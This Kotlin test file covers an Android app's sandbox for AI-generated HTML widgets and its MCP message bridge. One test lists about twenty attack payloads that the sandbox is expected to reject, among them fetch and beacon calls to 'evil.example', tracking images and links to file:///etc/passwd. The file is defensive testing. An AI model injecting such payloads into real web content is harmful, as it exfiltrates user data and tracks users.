package app.amber.feature.ui.components.message

import android.net.Uri
import android.webkit.WebResourceRequest
import app.amber.core.ai.generative.GenUiAndroidRuntime
import app.amber.core.ai.generative.GenUiStreamReducer
import app.amber.core.ai.generative.GuizangHtmlDeckValidator
import app.amber.core.settings.GenerativeUiSetting
import kotlinx.serialization.json.JsonArray
import kotlinx.serialization.json.JsonObject
import kotlinx.serialization.json.JsonPrimitive
import kotlinx.serialization.json.buildJsonObject
import kotlinx.serialization.json.int
import kotlinx.serialization.json.jsonObject
import kotlinx.serialization.json.jsonPrimitive
import kotlinx.serialization.json.put
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotEquals
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.RuntimeEnvironment
import org.robolectric.annotation.Config

@RunWith(RobolectricTestRunner::class)
@Config(sdk = [34], application = android.app.Application::class)
class GenUiWave3LiveSandboxAndBridgeTest {
    private val context get() = RuntimeEnvironment.getApplication()
    private val theme = GenUiLiveThemeTokens.defaultFor(isDark = false)

    @Test
    fun bundledOfflineRuntimesExistAndMissingRuntimeFailsCleanly() {
        for (path in listOf(
            GuizangHtmlDeckValidator.THREE_ASSET_PATH,
            GuizangHtmlDeckValidator.MOTION_ASSET_PATH,
            GuizangHtmlDeckValidator.LUCIDE_ASSET_PATH,
        )) {
            val bytes = context.assets.open(path).use { it.readBytes() }
            assertTrue("Expected non-empty bundled asset at $path", bytes.size > 1_000)
        }

        val validThreeHtml = """
            <!DOCTYPE html>
            <html><body>
            <canvas id="c"></canvas>
            <script src="amber-full-html://runtime/three.min.js"></script>
            <script>const scene = new THREE.Scene();</script>
            </body></html>
        """.trimIndent()
        val ok = GenUiLiveSandbox.prepareInlineDocument(
            rawHtml = validThreeHtml,
            runtimes = listOf("three", "THREE"),
            theme = theme,
            channelToken = "tok-1",
            assetAvailable = { assetPath ->
                runCatching { context.assets.open(assetPath).close(); true }.getOrDefault(false)
            },
        )
        assertTrue("Expected valid offline three document: ${ok.reason}", ok.valid)
        val prepared = requireNotNull(ok.prepared)
        assertEquals(listOf("three"), prepared.declaredRuntimes)
        assertTrue(prepared.html.contains("nonce=\"${prepared.nonce}\""))
        assertTrue(prepared.html.contains("https://live.amberagent.local/runtime/three.min.js"))
        assertTrue(prepared.responseHeaders["Content-Security-Policy"]!!.contains("sandbox allow-scripts; webrtc 'block'"))
        assertTrue(prepared.responseHeaders["Content-Security-Policy"]!!.contains("script-src 'unsafe-inline' https://live.amberagent.local/runtime/"))
        assertEquals("off", prepared.responseHeaders["X-DNS-Prefetch-Control"])

        // Missing runtime must fail cleanly without network fallback.
        val missing = GenUiLiveSandbox.prepareInlineDocument(
            rawHtml = validThreeHtml,
            runtimes = listOf("three"),
            theme = theme,
            channelToken = "tok-2",
            assetAvailable = { false },
        )
        assertFalse(missing.valid)
        assertTrue(missing.reason!!.contains("missing bundled offline runtime"))
    }

    @Test
    fun offlineSandboxBlocksEveryOutboundAndUnsafeAttackVector() {
        val attacks = listOf(
            """<script>fetch('https://evil.example/exfil')</script>""",
            """<script>new XMLHttpRequest()</script>""",
            """<script>new WebSocket('wss://evil.example/ws')</script>""",
            """<script>new RTCPeerConnection()</script>""",
            """<script>navigator.sendBeacon('https://evil.example')</script>""",
            """<script>new EventSource('https://evil.example/sse')</script>""",
            """<iframe src="https://evil.example"></iframe>""",
            """<button onclick="alert(1)">x</button>""",
            """<link rel="stylesheet" href="https://evil.example/a.css">""",
            """<style>@import url('https://evil.example/a.css');</style>""",
            """<style>body{background:url('https://evil.example/bg.png')}</style>""",
            """<img src="https://evil.example/track.gif">""",
            """<img src="blob:https://live.amberagent.local/123">""",
            """<svg><script>alert(1)</script></svg>""",
            """<script src="https://cdn.example.com/lib.js"></script>""",
            """<script src="amber-full-html-resource://proxy/a.js"></script>""",
            """<form action="https://evil.example"><input type="file"></form>""",
            """<a href="file:///etc/passwd">x</a>""",
            """<a href="content://provider/data">x</a>""",
            """<a href="intent://scan/#Intent;end">x</a>""",
            """<meta http-equiv="refresh" content="0;url=https://evil.example">""",
        )
        for (html in attacks) {
            val res = GenUiLiveSandbox.prepareInlineDocument(
                rawHtml = html,
                runtimes = emptyList(),
                theme = theme,
                channelToken = "tok",
            )
            assertFalse("Expected sandbox rejection for: $html", res.valid)
        }
    }

    @Test
    fun assetLoaderAndRequestInterceptorEnforceZeroNetworkAllowlist() {
        val prepared = requireNotNull(
            GenUiLiveSandbox.prepareInlineDocument(
                rawHtml = "<canvas id='c'></canvas><script>const x=1;</script>",
                runtimes = listOf("three"),
                theme = theme,
                channelToken = "tok",
            ).prepared,
        )
        GenUiLiveSandbox.registerDocument(prepared)
        try {
            val loader = GenUiLiveSandbox.createAssetLoader(
                context = context,
                allowedDocId = { prepared.docId },
                assetOpener = { "/* bundled */".toByteArray() },
            )
            fun fakeReq(url: String, mainFrame: Boolean = true, redirect: Boolean = false): WebResourceRequest = object : WebResourceRequest {
                override fun getUrl(): Uri = Uri.parse(url)
                override fun isForMainFrame(): Boolean = mainFrame
                override fun isRedirect(): Boolean = redirect
                override fun hasGesture(): Boolean = false
                override fun getMethod(): String = "GET"
                override fun getRequestHeaders(): MutableMap<String, String> = mutableMapOf()
            }

            // Authorized active document -> 200 with CSP + sandbox headers
            val docResp = GenUiLiveSandbox.interceptRequest(loader, fakeReq(prepared.documentUrl))
            assertEquals(200, docResp.statusCode)
            assertTrue(docResp.responseHeaders["Content-Security-Policy"]!!.contains("sandbox allow-scripts"))

            // Authorized local runtime -> 200
            val rtResp = GenUiLiveSandbox.interceptRequest(
                loader,
                fakeReq("https://live.amberagent.local/runtime/three.min.js", mainFrame = false),
            )
            assertEquals(200, rtResp.statusCode)
            assertEquals("null", rtResp.responseHeaders["Access-Control-Allow-Origin"])

            // External URL, wrong docId, unknown runtime, vchart -> explicit 403
            for (blockedUrl in listOf(
                "https://example.com/pixel.png",
                "http://127.0.0.1:8080/leak",
                "https://live.amberagent.local/doc/other-doc.html",
                "https://live.amberagent.local/runtime/vchart.min.js",
                "https://amberagent.local/vchart.min.js",
            )) {
                val resp = GenUiLiveSandbox.interceptRequest(loader, fakeReq(blockedUrl))
                assertEquals("Expected 403 for $blockedUrl", 403, resp.statusCode)
            }

            assertEquals(403, GenUiLiveSandbox.interceptRequest(loader, fakeReq(prepared.documentUrl, redirect = true)).statusCode)
            assertEquals(403, GenUiLiveSandbox.interceptRequest(loader, fakeReq(prepared.documentUrl, mainFrame = false)).statusCode)
            val undeclaredRuntime = fakeReq("https://live.amberagent.local/runtime/motion.min.js", mainFrame = false)
            assertEquals(403, GenUiLiveSandbox.interceptRequest(loader, undeclaredRuntime).statusCode)
        } finally {
            GenUiLiveSandbox.unregisterDocument(prepared.docId)
        }
    }

    @Test
    fun liveCharCapMapsLegacyAndroidDefaultToContract28000AndRespectsExplicitOverride() {
        assertEquals(28_000, GenUiAndroidRuntime.effectiveLiveMaxChars(GenerativeUiSetting()))
        assertEquals(12_000, GenUiAndroidRuntime.effectiveLiveMaxChars(GenerativeUiSetting(maxWidgetCodeChars = 12_000)))
        assertEquals(8_000, GenUiAndroidRuntime.effectiveLiveMaxChars(GenerativeUiSetting(maxWidgetCodeChars = 8_000)))
        assertEquals(1_000, GenUiAndroidRuntime.effectiveLiveMaxChars(GenerativeUiSetting(maxWidgetCodeChars = 100)))
        assertEquals(65_536, GenUiAndroidRuntime.effectiveLiveMaxChars(GenerativeUiSetting(maxWidgetCodeChars = 999_999)))
    }

    @Test
    fun mcpAppsBridgeEnforcesHandshakeDeduplicationStaleGenerationAndToolCallDenial() {
        val delivered = mutableListOf<Pair<String, JsonObject>>()
        val hostContext = GenUiMcpHostContext(
            theme = theme,
            viewportWidth = 390,
            displayMode = GenUiMcpDisplayMode.INLINE,
            platform = "android",
            surfaceId = "live_1",
            revision = 1,
        )
        val bridge = GenUiMcpAppsBridgeController(
            surfaceId = "live_1",
            revision = 1,
            initialHostContext = hostContext,
            deliverToPage = { method, params -> delivered.add(method to params) },
        )
        var pendingConfirm: GenUiMcpPendingMessageConfirmation? = null
        var lastHeight = 0f
        var displayMode = GenUiMcpDisplayMode.INLINE
        bridge.callbacks = object : GenUiMcpAppsBridgeController.Callbacks {
            override fun onSizeChanged(height: Float, hostGeneration: Int) {
                lastHeight = height
            }
            override fun onRequestDisplayMode(requested: GenUiMcpDisplayMode): GenUiMcpDisplayMode {
                displayMode = requested
                return requested
            }
            override fun onMessageRequested(confirmation: GenUiMcpPendingMessageConfirmation): Boolean {
                pendingConfirm = confirmation
                return true
            }
        }
        val gen1 = bridge.beginGeneration("secret-token-1")

        // Business call before handshake -> -32001
        val preInit = bridge.handleInboundMessage(
            buildJsonObject {
                put("jsonrpc", "2.0")
                put("id", 1)
                put("method", "ui/request-display-mode")
                put("params", buildJsonObject { put("mode", "fullscreen") })
            },
            fromGeneration = gen1,
        )!!
        assertEquals(-32001, preInit["error"]!!.jsonObject["code"]!!.jsonPrimitive.int)

        // Handshake ui/initialize
        val initResp = bridge.handleInboundMessage(
            buildJsonObject {
                put("jsonrpc", "2.0")
                put("id", "init-1")
                put("method", "ui/initialize")
                put("params", buildJsonObject { put("protocolVersion", "2026-01-26") })
            },
            fromGeneration = gen1,
        )!!
        val result = initResp["result"]!!.jsonObject
        assertEquals("2026-01-26", result["protocolVersion"]!!.jsonPrimitive.content)
        val caps = result["hostCapabilities"]!!.jsonObject
        assertNull("tools/call must never be declared", caps["tools"])
        assertEquals(true, caps["updateModelContext"]!!.jsonPrimitive.content.toBoolean())
        assertEquals(true, caps["message"]!!.jsonPrimitive.content.toBoolean())

        // Duplicate request ID -> -32600
        val dupId = bridge.handleInboundMessage(
            buildJsonObject {
                put("jsonrpc", "2.0")
                put("id", "init-1")
                put("method", "ui/initialize")
                put("params", buildJsonObject { put("protocolVersion", "2026-01-26") })
            },
            fromGeneration = gen1,
        )!!
        assertEquals(-32600, dupId["error"]!!.jsonObject["code"]!!.jsonPrimitive.int)

        // Queue outbound notification before initialized, verify flush on ui/notifications/initialized
        bridge.sendToolInput(buildJsonObject { put("k", "v") })
        assertTrue(delivered.isEmpty())
        assertNull(
            bridge.handleInboundMessage(
                buildJsonObject {
                    put("jsonrpc", "2.0")
                    put("method", "ui/notifications/initialized")
                },
                fromGeneration = gen1,
            ),
        )
        assertEquals(1, delivered.size)
        assertEquals("ui/notifications/tool-input", delivered.first().first)

        // tools/call is explicitly denied (-32001)
        val toolsCall = bridge.handleInboundMessage(
            buildJsonObject {
                put("jsonrpc", "2.0")
                put("id", 2)
                put("method", "tools/call")
                put("params", buildJsonObject { put("name", "shell") })
            },
            fromGeneration = gen1,
        )!!
        assertEquals(-32001, toolsCall["error"]!!.jsonObject["code"]!!.jsonPrimitive.int)

        // update-model-context filters forbidden keys
        val ctxResp = bridge.handleInboundMessage(
            buildJsonObject {
                put("jsonrpc", "2.0")
                put("id", 3)
                put("method", "ui/update-model-context")
                put(
                    "params",
                    buildJsonObject {
                        put(
                            "content",
                            buildJsonObject {
                                put("angle", 45)
                                put("token", "leaked")
                                put("cookie", "leaked")
                                put("password", "leaked")
                            },
                        )
                    },
                )
            },
            fromGeneration = gen1,
        )!!
        assertEquals(true, ctxResp["result"]!!.jsonObject["accepted"]!!.jsonPrimitive.content.toBoolean())
        assertEquals(setOf("angle"), bridge.stagedModelContext.keys)

        // ui/message triggers native confirmation and returns pending_user_confirmation
        val msgResp = bridge.handleInboundMessage(
            buildJsonObject {
                put("jsonrpc", "2.0")
                put("id", 4)
                put("method", "ui/message")
                put("params", buildJsonObject { put("text", "采用 45 度方案") })
            },
            fromGeneration = gen1,
        )!!
        assertEquals("pending_user_confirmation", msgResp["result"]!!.jsonObject["status"]!!.jsonPrimitive.content)
        assertEquals("采用 45 度方案", pendingConfirm?.text)

        // size-changed notification updates height with no response
        assertNull(
            bridge.handleInboundMessage(
                buildJsonObject {
                    put("jsonrpc", "2.0")
                    put("method", "ui/notifications/size-changed")
                    put("params", buildJsonObject { put("height", 310) })
                },
                fromGeneration = gen1,
            ),
        )
        assertEquals(310f, lastHeight, 0.01f)

        // Stale generation -> -32002 with zero side effect
        val gen2 = bridge.beginGeneration("secret-token-2")
        assertNotEquals(gen1, gen2)
        val stale = bridge.handleInboundMessage(
            buildJsonObject {
                put("jsonrpc", "2.0")
                put("id", 5)
                put("method", "ui/request-display-mode")
                put("params", buildJsonObject { put("mode", "fullscreen") })
            },
            fromGeneration = gen1,
        )!!
        assertEquals(-32002, stale["error"]!!.jsonObject["code"]!!.jsonPrimitive.int)
        assertEquals(GenUiMcpDisplayMode.INLINE, displayMode)
    }

    @Test
    fun livePoolEnforces4And2CapsOffscreen2sEvictionProtectionAndSingleCrashRebuild() {
        var clock = 1_000L
        val pool = GenUiLivePoolCoordinator(
            maxTotalInline = 4,
            maxInteractiveLive = 2,
            offscreenGraceMs = 2_000L,
            maxCrashRebuilds = 1,
            nowMs = { clock },
        )

        // Mount 2 previews + 2 Live = peak 4/2
        assertNotNull(pool.acquireSlot("p1", GenUiInlineSlotKind.PREVIEW))
        clock += 10
        assertNotNull(pool.acquireSlot("p2", GenUiInlineSlotKind.PREVIEW))
        clock += 10
        val l1 = requireNotNull(pool.acquireSlot("l1", GenUiInlineSlotKind.LIVE))
        clock += 10
        val l2 = requireNotNull(pool.acquireSlot("l2", GenUiInlineSlotKind.LIVE))
        assertEquals(4, pool.totalActiveCount())
        assertEquals(2, pool.liveActiveCount())

        // A visible slot stays mounted while another visible card waits for capacity.
        assertNull(pool.acquireSlot("l3", GenUiInlineSlotKind.LIVE))
        assertNull(pool.acquireSlot("p3", GenUiInlineSlotKind.PREVIEW))

        // Protect l1 (fullscreen) and l2 (interacting): 3rd Live cannot evict protected slots
        pool.setProtection("l1", fullscreen = true)
        pool.setProtection("l2", interacting = true)
        assertNull(pool.acquireSlot("l3", GenUiInlineSlotKind.LIVE))

        // Unprotect l2 and move offscreen -> after 2s grace it is swept, allowing l3
        pool.setProtection("l2", interacting = false)
        pool.setVisibility("l2", visible = false)
        clock += 1_500L
        assertTrue(pool.sweepExpiredOffscreen().isEmpty())
        clock += 600L
        assertEquals(listOf("l2"), pool.sweepExpiredOffscreen())

        val l3 = requireNotNull(pool.acquireSlot("l3", GenUiInlineSlotKind.LIVE))
        assertEquals(2, pool.liveActiveCount())
        assertTrue(pool.totalActiveCount() <= 4)

        // Crash recovery permits at most 1 rebuild
        assertTrue(pool.recordCrashAndCanRebuild(l3.slotId))
        assertFalse(pool.recordCrashAndCanRebuild(l3.slotId))

        // Fullscreen instance preservation: same slot keeps same instanceId without eviction
        assertEquals(l1.instanceId, pool.slot("l1")!!.instanceId)

        // Bounded 32-entry state cache
        val cache = GenUiLiveStateCache(maxEntries = 32)
        for (i in 1..40) {
            cache.save(GenUiLiveStateKey("c", "b", "m$i", "s$i", 1), """{"step":$i}""")
        }
        assertEquals(32, cache.size())
    }

    @Test
    fun mobileHeightPolicyCapsAt440IgnoresSmallDeltaAndLocksOscillation() {
        val policy = GenUiLiveHeightPolicy(configuredMaxHeight = 720f)
        assertEquals(220f, policy.currentHeight, 0.01f)
        assertEquals(440f, policy.maxInlineHeight, 0.01f)

        // <= 2dp ignored & stale generation ignored
        assertNull(policy.applyReportedHeight(222f, reportedGeneration = 1, activeGeneration = 1))
        assertNull(policy.applyReportedHeight(320f, reportedGeneration = 1, activeGeneration = 2))

        // Clamp above 440 marks exceedsInlineCap
        assertEquals(440f, policy.applyReportedHeight(600f, 1, 1)!!, 0.01f)
        assertTrue(policy.exceedsInlineCap)

        // Oscillation detection (A -> B -> A -> B locks to max)
        val osc = GenUiLiveHeightPolicy(configuredMaxHeight = 440f)
        osc.updateWidth(360f)
        assertEquals(260f, osc.applyReportedHeight(260f, 1, 1)!!, 0.01f)
        assertEquals(240f, osc.applyReportedHeight(240f, 1, 1)!!, 0.01f)
        assertEquals(260f, osc.applyReportedHeight(260f, 1, 1)!!, 0.01f)
        // 4th alternating value triggers oscillation lock at 260
        osc.applyReportedHeight(240f, 1, 1)
        assertNull(osc.applyReportedHeight(250f, 1, 1))
    }

    @Test
    fun renderLiveWidgetToolValidatesAndRejectsRemoteHtml() {
        val validInput = """{"fallback":"离线物理弹簧模拟器","html":"<canvas id=\"c\"></canvas><script>const k=1;</script>","initialHeight":280,"runtime":["three"]}"""
        val ok = GenUiStreamReducer.fromRenderLiveToolInput(validInput, surfaceId = "live_call_1")
        assertTrue(ok.valid)
        assertEquals("live", ok.snapshot!!.mode)
        assertEquals(listOf("three"), (ok.snapshot!!.live!!["runtime"] as JsonArray).map { it.jsonPrimitive.content })

        val badInput = """{"fallback":"坏示例","html":"<script src=\"https://cdn.example.com/x.js\"></script>"}"""
        val bad = GenUiStreamReducer.fromRenderLiveToolInput(badInput, surfaceId = "live_call_bad")
        assertFalse(bad.valid)
    }
}
